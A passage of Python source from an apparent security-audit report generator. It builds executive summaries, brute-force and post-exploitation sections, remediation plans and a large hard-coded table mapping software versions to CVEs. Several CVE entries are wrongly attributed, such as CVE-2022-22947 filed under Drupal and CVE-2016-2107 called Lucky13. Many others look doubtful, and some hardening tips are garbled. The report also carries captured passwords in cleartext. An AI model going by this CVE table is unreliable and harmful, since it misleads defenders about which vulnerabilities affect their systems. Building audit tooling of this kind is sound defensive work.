            'unique_finding_count': len(deduped_vulns),
        }
        # Never silently drop findings: when the cap kicks in, say so.
        if len(deduped_vulns) > self.MAX_REPORT_FINDINGS:
            summary['findings_truncated'] = {
                'shown': len(filtered_vulns),
                'total_unique': len(deduped_vulns),
                'raw': len(all_vulns),
                'note': ('Report cap of %d unique findings reached; %d lower-'
                         'severity unique finding(s) are not itemized here. '
                         'Regenerate with a higher cap or use the CSV export '
                         'for the full list.'
                         % (self.MAX_REPORT_FINDINGS,
                            len(deduped_vulns) - len(filtered_vulns))),
            }

        report = {
            'athena_security_audit': {
                'target': results.get('target', 'Unknown'),
                'timestamp': results.get('timestamp', datetime.now().isoformat()),
                'executive_summary': self._generate_executive_summary(critical_vulns, high_vulns, medium_vulns, unique_exploits, no_findings=no_findings),
                'audit_summary': summary,
                'discovery_findings': {
                    'ran': self._discovery_ran(discovery),
                    'technologies': discovery.get('technologies') or [],
                    'technologies_with_confidence': discovery.get('technologies_with_confidence') or [],
                    'open_ports': discovery.get('ports') or [],
                    'urls': discovery.get('urls') or [],
                    'subdomains': discovery.get('subdomains') or [],
                    'admin_panels': discovery.get('admin_panels') or [],
                    'login_forms': discovery.get('login_forms') or [],
                    'waf': discovery.get('waf') or {},
                },
                'no_vulnerabilities_found': no_findings,
                'tech_stack_hardening': self.generate_tech_suggestions(discovery.get('technologies') or [], discovery.get('technologies_with_confidence') or []),
                'cve_intelligence': self.generate_cve_lookup(discovery.get('technologies') or [], discovery.get('technologies_with_confidence') or []),
                'cve_mapping': results.get('cve_mapping', []) or [],
                'external_tools': results.get('external_tools', []) or [],
                'detailed_analysis': vulnerability_details,
                'demonstrated_impact': unique_exploits,
                'exploitation_attempts': exploitation_attempts,
                'bruteforce_findings': self._summarize_bruteforce(results.get('bruteforce', {})),
                'service_enumeration': self._summarize_enumeration(results.get('enumeration', {})),
                'ai_assistant': self._summarize_ai(results.get('ai_analysis', {})),
                'post_assessment': self._summarize_post_assessment(results.get('post_assessment', {})),
                'attack_path': results.get('attack_path', {}),
                'findings_registry': registry,
                'compliance_audit': self._generate_compliance_summary(filtered_vulns, results),
                'remediation_recommendations': self.generate_recommendations(filtered_vulns),
                'remediation_plan': self.generate_remediation_plan(filtered_vulns)
            }
        }

        # Reports travel outside the org: never leak the operator's home dir.
        return mask_paths_deep(report)

    def _summarize_bruteforce(self, bruteforce: Any) -> Dict[str, Any]:
        """Consolidate credential-attack results (web forms + services)."""
        if not bruteforce or not isinstance(bruteforce, dict):
            return {}
        web_logins = bruteforce.get('web_logins') or []
        service_creds = [c for c in (bruteforce.get('service_creds') or [])
                         if getattr(c, 'success', False)
                         or (isinstance(c, dict) and c.get('success'))]
        admin_panels = bruteforce.get('admin_panels') or []
        anon = bruteforce.get('anonymous_findings') or []
        return {
            'successful_web_logins': [
                {
                    'url': c.get('url', ''),
                    'username': c.get('username', ''),
                    'password': c.get('password', ''),
                    'method': c.get('method', ''),
                }
                for c in web_logins if isinstance(c, dict)
            ],
            'successful_service_logins': [
                {
                    'service': getattr(c, 'service', c.get('service', '')
                                       if isinstance(c, dict) else ''),
                    'host': getattr(c, 'host', c.get('host', '')
                                    if isinstance(c, dict) else ''),
                    'port': getattr(c, 'port', c.get('port', '')
                                    if isinstance(c, dict) else ''),
                    'username': getattr(c, 'username', c.get('username', '')
                                        if isinstance(c, dict) else ''),
                    'password': getattr(c, 'password', c.get('password', '')
                                        if isinstance(c, dict) else ''),
                }
                for c in service_creds
            ],
            'admin_panels': [
                {'url': p.get('url', ''),
                 'panel_type': p.get('panel_type', 'UNKNOWN'),
                 'status': p.get('status', '')}
                for p in admin_panels if isinstance(p, dict)
            ],
            'anonymous_access': [
                {'service': a.get('service', ''), 'host': a.get('host', ''),
                 'port': a.get('port', ''), 'detail': a.get('detail', '')}
                for a in anon if isinstance(a, dict)
            ],
            'spray_lockouts': [
                {'url': l.get('url', ''), 'detail': l.get('detail', '')}
                for l in (bruteforce.get('spray_lockouts') or [])
                if isinstance(l, dict)
            ],
            'web_logins_found': len(web_logins),
        }

    def _summarize_enumeration(self, enumeration: Any) -> Dict[str, Any]:
        """Normalize service enumeration results (SMTP/POP3/IMAP/SMB/SNMP)."""
        if not enumeration or not isinstance(enumeration, dict):
            return {}
        summary: Dict[str, Any] = {}
        for service, data in enumeration.items():
            if not isinstance(data, dict):
                summary[service] = data
                continue
            summary[service] = {
                'accessible': data.get('accessible', False),
                'banner': str(data.get('banner', ''))[:300],
            }
            for key in ('os_version', 'shares', 'transport', 'community',
                        'users', 'domains', 'capabilities'):
                if data.get(key):
                    summary[service][key] = data[key]
        return summary

    def _summarize_ai(self, ai_analysis: Any) -> Dict[str, Any]:
        """Compact, advisory-only view of the AI pass for the report."""
        if not ai_analysis or not isinstance(ai_analysis, dict):
            return {}
        statements = ai_analysis.get('statements') or []
        validated = ai_analysis.get('validated_findings') or []
        hypotheses = ai_analysis.get('false_positive_hypotheses') or []
        filtered = ai_analysis.get('filtered_findings') or []
        summary = {
            'provider': ai_analysis.get('provider', ''),
            'model': ai_analysis.get('model', ''),
            'advisory_only': True,
            'statement_count': len(statements),
            'false_positive_hypotheses': len(hypotheses),
            'validated_statements': len(validated),
            'findings_suggested_as_false_positive': len(filtered),
            'consolidation': ai_analysis.get('consolidation', {}),
            'statements': statements[:50],
            'false_positive_details': filtered[:50],
        }
        if ai_analysis.get('filtered_indices'):
            summary['filtered_finding_indices'] = ai_analysis['filtered_indices'][:200]
        return summary

    def _summarize_post_assessment(self, post_assessment: Any) -> Any:
        """Normalize the structured post-exploitation assessment section."""
        if not post_assessment:
            return {}
        if not isinstance(post_assessment, dict):
            return {"raw": str(post_assessment)[:2000]}
        summary = {"engagement_id": post_assessment.get("engagement_id", ""),
                   "sessions": []}
        for session in (post_assessment.get("sessions") or []):
            if not isinstance(session, dict):
                continue
            modules = session.get("modules") or {}
            if not isinstance(modules, dict):
                modules = {}
            summary["sessions"].append({
                "session_id": session.get("session_id", ""),
                "target": session.get("target", ""),
                "status": {
                    name: (mod.get("status") if isinstance(mod, dict) else None)
                    for name, mod in modules.items()
                },
                "findings_count": sum(
                    len(mod.get("findings", []) or []) for mod in modules.values()
                    if isinstance(mod, dict)
                ),
            })
        return summary

    def _summarize_findings(self, findings: Any) -> List[Dict]:
        """Flatten the findings registry into a report-safe list."""
        if not findings:
            return []
        if isinstance(findings, dict):
            findings = findings.get("findings", [])
        result = []
        for f in findings if isinstance(findings, list) else []:
            if not isinstance(f, dict):
                continue
            result.append({
                "id": f.get("id", ""),
                "title": f.get("title", ""),
                "severity": f.get("severity", "info"),
                "state": f.get("state", "discovered"),
                "affected_asset": f.get("affected_asset", ""),
                "confidence": f.get("confidence", 0.0),
            })
        return result

    def _calculate_overall_risk(self, critical: List, high: List,
                                medium: List = None) -> str:
        """Calculate overall risk level.

        Medium findings count: a stack of MEDIUMs (missing headers,
        directory listings, ...) is a MEDIUM risk, not LOW.
        """
        if len(critical) > 0:
            return 'CRITICAL'
        elif len(high) > 3:
            return 'HIGH'
        elif len(high) > 0:
            return 'MEDIUM'
        elif medium and len(medium) > 0:
            return 'MEDIUM'
        else:
            return 'LOW'

    def _generate_executive_summary(self, critical, high, medium, exploits, no_findings: bool = False):
        """Generate high-level executive summary focused on risk and business impact."""
        impact_score = (len(critical) * 10) + (len(high) * 3) + (len(exploits) * 5)
        
        if no_findings:
            return {
                'overview': 'No exploitable vulnerabilities were identified during the automated assessment.',
                'compliance_impact': 'POSITIVE',
                'summary_description': 'The target passed the automated scan with no CRITICAL, HIGH, or MEDIUM severity findings. Review discovered assets for completeness of the assessment scope.',
                'key_actions': [
                    'Review discovered URLs, ports, and technologies to confirm scan coverage.',
                    'Verify that only authorized assets are exposed to the internet.',
                    'Schedule periodic re-assessment to account for new technologies and CVEs.'
                ]
            }

        if impact_score >= 50:
            level = 'SEVERE'
            desc = 'Immediate threat to business operations and data integrity.'
        elif impact_score >= 25:
            level = 'HIGH'
            desc = 'Significant risk requiring urgent management attention.'
        else:
            level = 'MODERATE'
            desc = 'Manageable risk profile requiring scheduled patching.'

        return {
            'overview': f'Audit identified {len(critical)} CRITICAL and {len(high)} HIGH severity findings.',
            'compliance_impact': level,
            'summary_description': desc,
            'key_actions': [
                'Isolate affected systems if CRITICAL vulnerabilities exist.',
                'Deploy WAF signatures to mitigate injection attempts.',
                'Schedule patching for all identified vulnerabilities.',
                'Conduct follow-up verification audit after remediation.'
            ]
        }

    def generate_recommendations(self, vulnerabilities: List[Dict]) -> List[Dict]:
        """One consolidated, concrete fix per weakness class detected.

        Design rules (each one fixes a bug seen in live reports):

        * every finding resolves through :func:`resolve_fix`, so a real
          finding always carries a real fix - the
          "investigate this finding against vendor guidance" placeholder is
          gone;
        * severity and timeline come from the findings themselves (highest
          observed wins for a class), not from a guess baked into the table;
        * findings of the same class collapse into ONE entry.  Two rows that
          only differ by phrasing ("Directory Listing" vs "Directory Listing
          Enabled") used to emit two entries with two different severities;
        * findings are never dropped: an unknown class keeps its own label
          and still gets an actionable fix, and pure observations (DNS /
          certificate / fingerprint rows) resolve to an honest "nothing to
          patch - record it and re-look" advisory instead of input-hardening
          text that made no sense for them.
        """
        timeline_map = {'CRITICAL': 'Immediate', 'HIGH': 'Urgent',
                        'MEDIUM': 'Scheduled', 'LOW': 'Scheduled',
                        'INFO': 'Scheduled'}
        sev_rank = {'CRITICAL': 0, 'HIGH': 1, 'MEDIUM': 2, 'LOW': 3, 'INFO': 4}

        def _sev(raw: Any) -> str:
            s = str(raw or 'MEDIUM').strip().upper()
            return s if s in sev_rank else 'MEDIUM'

        grouped: Dict[str, Dict[str, Any]] = {}
        first_seen: List[str] = []
        for vuln in vulnerabilities or []:
            if not isinstance(vuln, dict):
                continue
            vtype = vuln.get('type', '')
            if not vtype:
                continue
            issue, fix = resolve_fix(vtype)
            if not issue:
                continue
            entry = grouped.get(issue)
            if entry is None:
                grouped[issue] = {
                    'issue': issue,
                    'severity': _sev(vuln.get('severity')),
                    'recommendation': fix,
                    'steps': fix_steps(fix),
                }
                first_seen.append(issue)
            else:
                # worst severity across every finding of this class
                if sev_rank[_sev(vuln.get('severity'))] < sev_rank[entry['severity']]:
                    entry['severity'] = _sev(vuln.get('severity'))

        if not grouped:
            hardening = ('Implement regular security patching and monitoring: '
                         'keep software and templates updated, review the '
                         'exposed surface each release, and re-run the scan '
                         'after every change.')
            return [{
                'issue': 'General Hardening',
                'severity': 'MEDIUM',
                'recommendation': hardening,
                'steps': fix_steps(hardening),
                'timeline': 'Scheduled',
            }]

        # Highest severity first, original order kept inside a severity band
        ordered = sorted(first_seen,
                         key=lambda k: (sev_rank[grouped[k]['severity']],
                                        first_seen.index(k)))
        recommendations = []
        for issue in ordered:
            entry = grouped[issue]
            recommendations.append({
                'issue': entry['issue'],
                'severity': entry['severity'],
                'recommendation': entry['recommendation'],
                'steps': entry['steps'],
                'timeline': timeline_map.get(entry['severity'], 'Scheduled'),
            })
        return recommendations

    def generate_tech_suggestions(self, technologies: List[str], technologies_with_confidence: List[Dict] = None) -> List[Dict]:
        """Generate technology-specific hardening suggestions."""
        suggestions = []
        techs = [t.lower() for t in (technologies or []) if isinstance(t, str)]

        mapping = {
            'cloudflare': 'Verify origin shielding and authenticated origin pulls.',
            'wordpress': 'Update core/plugins and disable XML-RPC if unused.',
            'nginx': 'Disable server tokens and check for insecure vhost configurations.',
            'php': 'Disable display_errors and enable allow_url_fopen=Off in php.ini.',
            'laravel': 'Ensure APP_DEBUG is false and APP_KEY is correctly set.',
            'apache': 'Disable server tokens, directory listing, and mod_info/status if unused.',
            'iis': 'Remove unnecessary ISAPI handlers and disable WebDAV if unused.',
            'drupal': 'Keep core and modules updated; disable unreliable contributed modules.',
            'joomla': 'Remove unnecessary extensions and enable Two-Factor Authentication.',
            'magento': 'Apply latest security patches and disable developer mode in production.',
            'tomcat': 'Remove example apps and disable AJP connector if unused (Ghostcat mitigation).',
            'node.js': 'Avoid running as root; set NODE_ENV=production; use helmet.js.',
            'python': 'Use virtual environments and pin dependencies with known-good hashes.',
            'express': 'Disable x-powered-by header and implement rate limiting.',
            'asp.net': 'Set customErrors mode=On and enable request validation.',
            'spring': 'Disactuator endpoints in production unless secured; use Spring Security.',
        }

        for t in techs:
            for key, suggestion in mapping.items():
                if key in t:
                    suggestions.append({
                        'technology': t,
                        'suggestion': suggestion
                    })
        return suggestions

    _CVE_CACHE: Dict[str, List[Dict]] = {}
    _CVE_CACHE_TTL: float = 0
    _CVE_CACHE_DURATION: int = 3600  # 1 hour

    def generate_cve_lookup(self, technologies: List[str], technologies_with_confidence: List[Dict] = None) -> List[Dict]:
        """Map detected versioned technologies to known CVEs using live NVD API + curated fallback.

        Only technologies with confidence >= 2 are processed for CVE lookup.
        """
        if technologies_with_confidence:
            filtered = [t.get('technology') for t in (technologies_with_confidence or [])
                        if isinstance(t, dict) and t.get('confidence', 3) >= 2 and t.get('technology')]
            return self._generate_cve_lookup_sync(filtered)
        return self._generate_cve_lookup_sync(technologies)

    @staticmethod
    def _version_lte(v1: str, v2: str) -> bool:
        """Check if version v1 is <= v2 (semver-aware)."""
        try:
            p1 = [int(x) for x in v1.split('.')]
            p2 = [int(x) for x in v2.split('.')]
            for i in range(max(len(p1), len(p2))):
                a = p1[i] if i < len(p1) else 0
                b = p2[i] if i < len(p2) else 0
                if a != b:
                    return a <= b
            return True
        except (ValueError, IndexError):
            return False

    def _get_curated_cve(self, name_lower: str, version: str) -> Optional[List[str]]:
        """Return CVEs for (tech, version) from curated map + version range matching."""
        if not version:
            return None
        # Strip build metadata, pre-release tags
        version = version.split('+')[0].split('-')[0]
        known_vulns = {
            'apache': {
                '2.4.49': ['CVE-2021-41773 - Path Traversal & RCE in Apache 2.4.49'],
                '2.4.50': ['CVE-2021-42013 - RCE bypass for CVE-2021-41773'],
                '2.4.48': ['CVE-2021-44790 - mod_lua RCE in Apache <= 2.4.48'],
                '2.4.46': ['CVE-2021-40438 - SSRF in mod_proxy (affects 2.4.30-2.4.46)'],
                '2.4.43': ['CVE-2021-33193 - HTTP/2 request splitting'],
                '2.4.39': ['CVE-2019-10081 - HTTP/2 push request memory corruption'],
                '2.4.38': ['CVE-2019-0211 - Privilege escalation via shared memory'],
                '2.4.37': ['CVE-2019-0215 - mod_ssl access control bypass'],
                '2.4.35': ['CVE-2018-11763 - mod_http2 denial of service'],
                '2.4.34': ['CVE-2018-8011 - mod_md denial of service'],
                '2.4.33': ['CVE-2018-1303 - mod_cache_sm problem'],
                '2.4.29': ['CVE-2017-15710 - mod_auth_digest out-of-bounds write'],
                '2.2.32': ['CVE-2017-9798 - ap_getword() buffer overread'],
            },
            'nginx': {
                '1.25.0': ['CVE-2023-44487 - HTTP/2 rapid reset DoS'],
                '1.22.0': ['CVE-2022-41741 - Memory disclosure in ngx_http_mp4_module'],
                '1.21.0': ['CVE-2021-3618 - ALPACA TLS triple handshake attack'],
                '1.20.0': ['CVE-2021-23017 - DNS Spoofing via resolver (affects 0.6.18-1.20.0)'],
                '1.16.1': ['CVE-2019-20372 - Directory traversal in error_page'],
                '1.14.0': ['CVE-2018-16845 - Memory disclosure in MP4 module'],
                '1.13.0': ['CVE-2017-7529 - Integer overflow in range filter'],
                '1.12.0': ['CVE-2017-7529 - Integer overflow in range filter'],
                '1.10.0': ['CVE-2016-4450 - NULL pointer dereference'],
                '1.4.0': ['CVE-2013-2028 - Stack buffer overflow in chunked encoding'],
            },
            'php': {
                '8.3.0': ['CVE-2023-3824 - DoS via header injection in iconv'],
                '8.2.0': ['CVE-2023-3247 - FILTER_VALIDATE_URL bypass'],
                '8.1.0': ['CVE-2021-21703 - Local privilege escalation in PHP-FPM'],
                '8.0.28': ['CVE-2023-0567 - PHAR deserialization via phar:// wrapper'],
                '8.0.0': ['CVE-2021-21703 - Local privilege escalation in PHP-FPM'],
                '7.4.33': ['CVE-2023-3247 - FILTER_VALIDATE_URL bypass'],
                '7.4.30': ['CVE-2022-31631 - SQL injection via PDO'],
                '7.4.0': ['CVE-2019-11048 - HTTP header injection via LDAP'],
                '7.3.0': ['CVE-2018-17082 - URL heap corruption in EXIF parser'],
                '7.2.0': ['CVE-2018-10545 - Infinite loop in DBM database handler'],
                '7.1.0': ['CVE-2017-16642 - Invalid pointer in FILTER_VALIDATE_EMAIL'],
                '7.0.0': ['CVE-2016-7125 - Session module DoS via invalid session ID'],
                '5.6.30': ['CVE-2016-10397 - Memory corruption in WDDX decoder'],
                '5.6.0': ['CVE-2018-19518 - IMAP extension RCE'],
                '5.4.0': ['CVE-2013-1643 - SOAP client XXE injection'],
            },
            'wordpress': {
                '6.5.0': ['CVE-2024-2560 - Stored XSS via HTML tags in comments'],
                '6.3.0': ['CVE-2023-39999 - Open redirect via wp_validate_redirect'],
                '6.1.0': ['CVE-2022-3590 - Stored XSS via the Custom CSS feature'],
                '6.0.0': ['CVE-2022-29468 - Stored XSS via plugin upload'],
                '5.9.0': ['CVE-2022-21661 - SQL injection via WP_Term_Query'],
                '5.8.0': ['CVE-2021-39200 - Information disclosure via REST API'],
                '5.7.0': ['CVE-2021-29504 - Stored XSS via post meta'],
                '5.6.0': ['CVE-2021-24146 - Stored XSS via media upload'],
                '5.5.0': ['CVE-2020-28033 - Authenticated Stored XSS via post title'],
                '5.4.0': ['CVE-2020-28032 - Authenticated XSS via plugin name'],
                '5.3.0': ['CVE-2019-16787 - Stored XSS via crafted URL'],
                '5.0.0': ['CVE-2018-20148 - PHP object injection via PHAR deserialization'],
                '4.9.0': ['CVE-2017-1001000 - Path traversal in unzipping'],
                '4.8.0': ['CVE-2017-9066 - Cross-site request forgery in media library'],
                '4.7.0': ['CVE-2016-10033 - Remote code execution via PHPMailer'],
            },
            'drupal': {
                '10.0.0': ['CVE-2022-39261 - Access bypass in access policies'],
                '9.5.0': ['CVE-2023-31250 - Open redirect via drupal_goto'],
                '9.4.0': ['CVE-2022-25271 - Access bypass in workflows'],
                '9.3.0': ['CVE-2022-22947 - Open redirect in login'],
                '9.0.0': ['CVE-2020-13671 - XSS via RSS feed aggregation'],
                '8.9.0': ['CVE-2021-32677 - Third-party library XSS'],
                '8.8.0': ['CVE-2020-13664 - Arbitrary PHP code execution via file upload'],
                '8.7.0': ['CVE-2019-11279 - Stored XSS via REST module'],
                '8.6.0': ['CVE-2019-6339 - Remote code execution via Phar deserialization'],
                '7.70': ['CVE-2020-13663 - SQL injection via db_query'],
                '7.58': ['CVE-2018-7600 - Drupalgeddon RCE (SA-CORE-2018-002)'],
                '7.0.0': ['CVE-2018-7602 - Drupalgeddon2 RCE'],
            },
            'joomla': {
                '5.0.0': ['CVE-2023-40660 - XSS in media manager component'],
                '4.2.0': ['CVE-2023-23752 - Unauthenticated REST API info disclosure'],
                '4.0.0': ['CVE-2021-26033 - XSS via media manager'],
                '3.9.0': ['CVE-2020-10237 - XSS in com_users'],
                '3.8.0': ['CVE-2018-1000006 - SQL injection via com_fields'],
                '3.7.0': ['CVE-2017-8917 - SQL injection (Joomla! 3.7.0)'],
                '3.6.0': ['CVE-2016-9837 - XSS in com_messages'],
                '3.4.0': ['CVE-2015-8562 - Remote code execution via sessions'],
            },
            'magento': {
                '2.4.6': ['CVE-2023-29295 - XSS via customer data'],
                '2.4.5': ['CVE-2023-22299 - Stored XSS in admin panel'],
                '2.4.4': ['CVE-2022-35689 - RCE via cron job manipulation'],
                '2.4.0': ['CVE-2022-24060 - Stored XSS in admin panel'],
                '2.3.5': ['CVE-2021-21060 - SQL injection via customer data'],
                '2.3.0': ['CVE-2021-21059 - Authenticated RCE'],
                '2.2.0': ['CVE-2020-9682 - Unauthenticated RCE'],
                '2.1.0': ['CVE-2019-8115 - XSS in checkout'],
                '2.0.0': ['CVE-2018-6471 - Arbitrary file read via downloader'],
            },
            'laravel': {
                '9.0.0': ['CVE-2022-31279 - SQL injection via DB::raw()'],
                '8.80': ['CVE-2022-25828 - OAuth bypass in Socialite'],
                '8.0.0': ['CVE-2021-3129 - Ignition RCE (debug mode)'],
                '5.8.0': ['CVE-2019-11051 - XSS in markdown parser'],
            },
            'tomcat': {
                '10.1.0': ['CVE-2023-41080 - DoS via HTTP/2 connection handling'],
                '10.0.0': ['CVE-2022-22965 - Spring4Shell related bypass'],
                '9.0.65': ['CVE-2022-34305 - XSS in examples webapp'],
                '9.0.60': ['CVE-2022-23181 - Time of check/time of use in JNDI realm'],
                '9.0.50': ['CVE-2022-23181 - TOCTOU in JNDI realm'],
                '9.0.40': ['CVE-2021-41079 - DoS via crafted TLS message'],
                '9.0.30': ['CVE-2021-25122 - Information disclosure via session ID'],
                '9.0.0': ['CVE-2018-8037 - Open redirection via /..;param'],
                '8.5.0': ['CVE-2020-1938 - Ghostcat: AJP file read/RCE (CVE-2020-1938)'],
                '7.0.0': ['CVE-2017-12617 - RCE via PUT method'],
            },
            'iis': {
                '10.0': ['CVE-2023-38156 - Elevation of privilege via HPACK decoder'],
                '8.5': ['CVE-2022-22025 - DoS via crafted URL requests'],
                '7.5': ['CVE-2015-1635 - MS15-034: HTTP.sys RCE via Range header'],
                '6.0': ['CVE-2010-2730 - Buffer overflow in FastCGI'],
            },
            'openssh': {
                '9.3': ['CVE-2023-38408 - RCE via forwarding of PKCS#11 tokens'],
                '8.9': ['CVE-2023-28531 - Privilege escalation via ssh-agent'],
                '8.8': ['CVE-2021-41617 - Privilege escalation via authorized_keys'],
                '8.0': ['CVE-2019-6111 - Information disclosure via SCP'],
                '7.7': ['CVE-2018-20685 - Username enumeration via scp'],
                '7.2': ['CVE-2016-6210 - Username enumeration via SSHD'],
                '7.0': ['CVE-2015-6564 - Privilege escalation via sshd PAM'],
            },
            'mysql': {
                '8.0.34': ['CVE-2023-22108 - Buffer overflow in InnoDB'],
                '8.0.30': ['CVE-2022-47047 - DoS via crafted SQL query'],
                '8.0.0': ['CVE-2018-2767 - DoS via optimizer'],
                '5.7.0': ['CVE-2017-3313 - Remote code execution via yaSSL'],
                '5.6.0': ['CVE-2016-6662 - RCE via crafted my.cnf'],
            },
            'postgresql': {
                '16.0': ['CVE-2023-39417 - DoS via array subscripting'],
                '15.0': ['CVE-2023-2454 - Mitigation bypass in pgcrypto'],
                '14.0': ['CVE-2022-21724 - Denial of service via btree'],
                '13.0': ['CVE-2020-25694 - Account misidentification via SSCM'],
                '12.0': ['CVE-2020-1720 - ALTER .. DEPENDS ON EXTENSION misuse'],
                '11.0': ['CVE-2018-16850 - SQL injection via CREATE TRIGGER'],
                '10.0': ['CVE-2017-15099 - Privilege escalation via INSERT ... ON CONFLICT'],
                '9.6.0': ['CVE-2016-5423 - DoS via CASE expressions'],
            },
            'openssl': {
                '3.0.0': ['CVE-2023-38153 - DoS via crafted ASN.1'],
                '1.1.1': ['CVE-2023-3446 - DoS via DH key generation'],
                '1.1.0': ['CVE-2019-1547 - ECDSA side-channel attack'],
                '1.0.2': ['CVE-2016-2107 - Padding oracle in AES-CBC (Lucky13)'],
                '1.0.1': ['CVE-2014-0160 - Heartbleed: memory disclosure via heartbeat'],
            },
            'python': {
                '3.12.0': ['CVE-2023-40217 - DoS via marshalling'],
                '3.11.0': ['CVE-2023-24329 - URL parser bypass for blocklist'],
                '3.10.0': ['CVE-2021-3737 - Infinite loop in HTTP client'],
                '3.9.0': ['CVE-2021-29921 - IPv4 address spoofing via ipaddress module'],
                '3.8.0': ['CVE-2019-9740 - CRLF injection via urllib'],
                '3.7.0': ['CVE-2018-1000802 - Directory traversal in urllib'],
                '3.6.0': ['CVE-2020-27619 - XSS via Python CGI'],
                '2.7.0': ['CVE-2019-9948 - File disclosure via urllib CRLF injection'],
            },
            'node.js': {
                '20.0.0': ['CVE-2023-30584 - Path traversal in Module._load'],
                '18.0.0': ['CVE-2022-35256 - DoS via HTTP request smuggling'],
                '16.0.0': ['CVE-2021-22931 - Improper handling of untypical characters in proxy'],
                '14.0.0': ['CVE-2020-8252 - RCE via buffer overflow in realpath'],
                '12.0.0': ['CVE-2019-15604 - DoS via HTTP/2 memory exhaustion'],
                '10.0.0': ['CVE-2018-7158 - DoS via HTTP/2 malicious frames'],
            },
            'redis': {
                '7.0.0': ['CVE-2022-35951 - Lua sandbox escape'],
                '6.2.0': ['CVE-2022-35951 - Lua sandbox escape'],
                '6.0.0': ['CVE-2020-14147 - Integer overflow in Lua scripts'],
                '5.0.0': ['CVE-2019-10193 - LUA sandbox bypass via Redis'],
                '4.0.0': ['CVE-2017-10000 - DoS via crafted INSERT'],
                '3.2.0': ['CVE-2016-8339 - Buffer overflow in cluster process'],
            },
            'mongodb': {
                '7.0.0': ['CVE-2023-22130 - DoS via crafted BSON input'],
                '5.0.0': ['CVE-2021-32039 - DoS via crafted queries'],
                '4.4.0': ['CVE-2020-7921 - DoS via crafted LDAP query'],
                '4.2.0': ['CVE-2019-20976 - DoS via crafted LDAP bind'],
            },
            'docker': {
                '24.0.0': ['CVE-2023-26054 - Buildkit privilege escalation via cache mounts'],
                '20.10.0': ['CVE-2021-41091 - Moby information disclosure'],
                '19.03.0': ['CVE-2020-13401 - IPv6 address spoofing via docker networks'],
                '18.09.0': ['CVE-2019-13139 - Command injection via docker build'],
                '17.12.0': ['CVE-2018-15664 - Symlink swap attack during container build'],
            },
            'kubernetes': {
                '1.28.0': ['CVE-2023-3955 - Privilege escalation via kubelet'],
                '1.27.0': ['CVE-2023-2431 - Privilege escalation via subpath'],
                '1.24.0': ['CVE-2022-3172 - Privilege escalation via Aggregated API'],
                '1.22.0': ['CVE-2021-25741 - Symlink traversal via subpath'],
                '1.20.0': ['CVE-2020-8554 - Man-in-the-middle via ExternalName services'],
            },
            'gitlab': {
                '16.0.0': ['CVE-2023-2743 - Arbitrary file read via CI artifacts'],
                '14.0.0': ['CVE-2021-22205 - Unauthenticated RCE via ExifTool'],
            },
            'jenkins': {
                '2.400': ['CVE-2023-27899 - RCE via XStream deserialization'],
                '2.300': ['CVE-2022-45387 - RCE via crafted config file'],
                '2.200': ['CVE-2021-21690 - RCE via Agent-to-Controller access control'],
                '2.100': ['CVE-2020-2099 - XSS via build log output'],
                '2.0': ['CVE-2018-1000861 - RCE via crafted URL (CVE-2018-1000861)'],
            },
            'grafana': {
                '10.0.0': ['CVE-2023-3128 - SSRF via data source proxy'],
                '8.0.0': ['CVE-2021-28146 - SSRF via data source proxy'],
                '7.0.0': ['CVE-2020-13379 - SSRF via avatar URL processing'],
            },
            'prometheus': {
                '2.45.0': ['CVE-2023-3361 - DoS via exposition format parsing'],
                '2.40.0': ['CVE-2023-40569 - DoS via crafted text format'],
                '2.30.0': ['CVE-2022-46146 - RCE via query logging'],
                '2.20.0': ['CVE-2020-27847 - DoS via crafted query'],
            },
        }
        version = str(version or '')
        # Exact match first
        result = (known_vulns.get(name_lower) or {}).get(version)
        if result:
            return result
        # Try major.minor match (e.g., "8.0" matches "8.0.0")
        parts = version.split('.')
        if len(parts) >= 2:
            major_minor = '.'.join(parts[:2])
            result = (known_vulns.get(name_lower) or {}).get(major_minor)
            if result:
                return result
        return None

    def _query_nvd_api_sync(self, keyword: str) -> Optional[List[str]]:
        """Query live NVD API v2.0 for CVEs matching a keyword (synchronous).

        Delegates to :func:`modules.cve_mapper.nvd_fetch_sync`, which shares
        one process-wide rate gate and the ``NVD_API_KEY`` with the async
        ``CVEMapper`` client.  Previously this path was a second, private
        client with no API key, no throttle and an unclosed response, so a
        scan could burn double one IP's request budget and earn 403s (bug 3).
        """
        import time
        now_ts = time.time()
        if now_ts - self._CVE_CACHE_TTL < self._CVE_CACHE_DURATION and keyword in self._CVE_CACHE:
            return self._CVE_CACHE[keyword]
        data = nvd_fetch_sync({'keywordSearch': keyword, 'resultsPerPage': 5})
        if not data:
            return None
        try:
            vulnerabilities = data.get('vulnerabilities', []) or []
            results = []
            for item in vulnerabilities:
                if not isinstance(item, dict):
                    continue
                cve = item.get('cve') or {}
                if not isinstance(cve, dict):
                    continue
                cve_id = cve.get('id', '')
                descriptions = cve.get('descriptions', []) or []
                description = ''
                for d in descriptions:
                    if not isinstance(d, dict):
                        continue
                    if d.get('lang') == 'en':
                        description = str(d.get('value') or '')[:120]
                        break
                if cve_id:
                    results.append(f"{cve_id} - {description}" if description else cve_id)
            if results:
                self._CVE_CACHE[keyword] = results
                self._CVE_CACHE_TTL = now_ts
                return results
        except (TypeError, ValueError, json.JSONDecodeError) as e:
            logging.getLogger(__name__).debug(f"NVD API parse failed for '{keyword}': {e}")
        return None

    def _generate_cve_lookup_sync(self, technologies: List[str]) -> List[Dict]:
        results = []
        seen = set()
        for tech_str in (technologies or []):
            if not isinstance(tech_str, str):
                continue
            t = tech_str.strip()
            parts = t.rsplit(' ', 1)
            if len(parts) != 2:
                continue
            name, version = parts
            name_lower = name.lower()
            curated = self._get_curated_cve(name_lower, version)
            if curated is not None:
                cv = {'technology': t, 'known_cves': curated}
                key = f"{name_lower}:{version}"
                if key not in seen:
                    seen.add(key)
                    results.append(cv)
                continue
            api_res = self._query_nvd_api_sync(f"{name} {version}")
            if api_res:
                cv = {'technology': t, 'known_cves': api_res}
                key = f"nvd:{t}"
                if key not in seen:
                    seen.add(key)
                    results.append(cv)
            else:
                search_query = t.replace(' ', '+')
                cv = {'technology': t, 'search_url': f"https://nvd.nist.gov/search/search?query={search_query}"}
                key = f"search:{t}"
                if key not in seen:
                    seen.add(key)
                    results.append(cv)
        return results

    def generate_remediation_plan(self, vulnerabilities: List[Dict]) -> Dict:
        """Generate detailed multi-phase remediation plan."""
        critical = [v for v in (vulnerabilities or []) if isinstance(v, dict) and v.get('severity') == 'CRITICAL']
        high = [v for v in (vulnerabilities or []) if isinstance(v, dict) and v.get('severity') == 'HIGH']
        
        return {
            'phases': [
                {
                    'phase': 1,
                    'name': 'Emergency Remediation',
